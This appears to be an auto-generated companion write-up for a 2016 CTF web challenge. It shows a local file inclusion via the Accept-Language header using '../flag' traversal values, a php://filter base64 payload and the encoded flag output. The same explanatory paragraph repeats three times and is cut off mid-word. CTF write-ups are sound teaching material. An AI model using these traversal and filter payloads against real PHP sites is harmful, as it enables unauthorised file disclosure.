# Global Page (Web, 50pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D52CBE55286678E0`
> Repository: bl4de/ctf
> Original path: 2016/Tokyo_Westerns_MMA_CTF_2016/Global_Page_Web_50/README.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/Tokyo_Westerns_MMA_CTF_2016/Global_Page_Web_50/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2016
**Difficulty:** 

## Description

Welcome to TokyoWesterns' CTF! url: http://globalpage.chal.ctf.westerns.tokyo/

## Concept

Welcome to TokyoWesterns' CTF! url: http://globalpage.chal.ctf.westerns.tokyo/

## Objective

Reproduce the documented solution for Global Page (Web, 50pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

file

## Phases

### exploitation: Solution

GlobalPage welcomes us with a very short list of available links: After clicking one of them , we've got a list of PHP warnings from _include()_ function: What's most interesting here, a lot of them starting from language identifiers, like _pl_, _pl-PL_, _en-US_ and similar. The only place where those identifiers exist is _Accept-Language_ header in HTTP request: It seemed that application uses them to display user content in valid language (eg. for me it was Polish) and this feature is vulnerab

Documented artifact:
GET /?page=ctf HTTP/1.1
Host: globalpage.chal.ctf.westerns.tokyo
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_11_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/54.0.2827.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Referer: http://globalpage.chal.ctf.westerns.tokyo/
Accept-Encoding: gzip, deflate, sdch
Accept-Language: pl-PL,pl;q=0.8,en-US;q=0.6,en;q=0.4
Connection: close

**Expected:** Accept-Language: ../index
...
Accept-Language: ../flag

### exploitation: Solution (command 2)

GlobalPage welcomes us with a very short list of available links: After clicking one of them , we've got a list of PHP warnings from _include()_ function: What's most interesting here, a lot of them starting from language identifiers, like _pl_, _pl-PL_, _en-US_ and similar. The only place where those identifiers exist is _Accept-Language_ header in HTTP request: It seemed that application uses them to display user content in valid language (eg. for me it was Polish) and this feature is vulnerab

Documented artifact:
Warning:  
include(ctf/php://filter/convert.base64-encode/resource=flag.php): failed to open stream: No such file or directory in 
/var/www/globalpage/index.php 
on line 41

**Expected:** Accept-Language: ../index
...
Accept-Language: ../flag

### exploitation: Solution (command 3)

GlobalPage welcomes us with a very short list of available links: After clicking one of them , we've got a list of PHP warnings from _include()_ function: What's most interesting here, a lot of them starting from language identifiers, like _pl_, _pl-PL_, _en-US_ and similar. The only place where those identifiers exist is _Accept-Language_ header in HTTP request: It seemed that application uses them to display user content in valid language (eg. for me it was Polish) and this feature is vulnerab

Documented artifact:
PD9waHAKJGZsYWcgPSAiVFdDVEZ7SV9mb3VuZF9zaW1wbGVfTEZJfSI7Cg==

**Expected:** Accept-Language: ../index
...
Accept-Language: ../flag

## Source

- Repository: `bl4de/ctf`
- Path: `2016/Tokyo_Westerns_MMA_CTF_2016/Global_Page_Web_50/README.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/Tokyo_Westerns_MMA_CTF_2016/Global_Page_Web_50/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
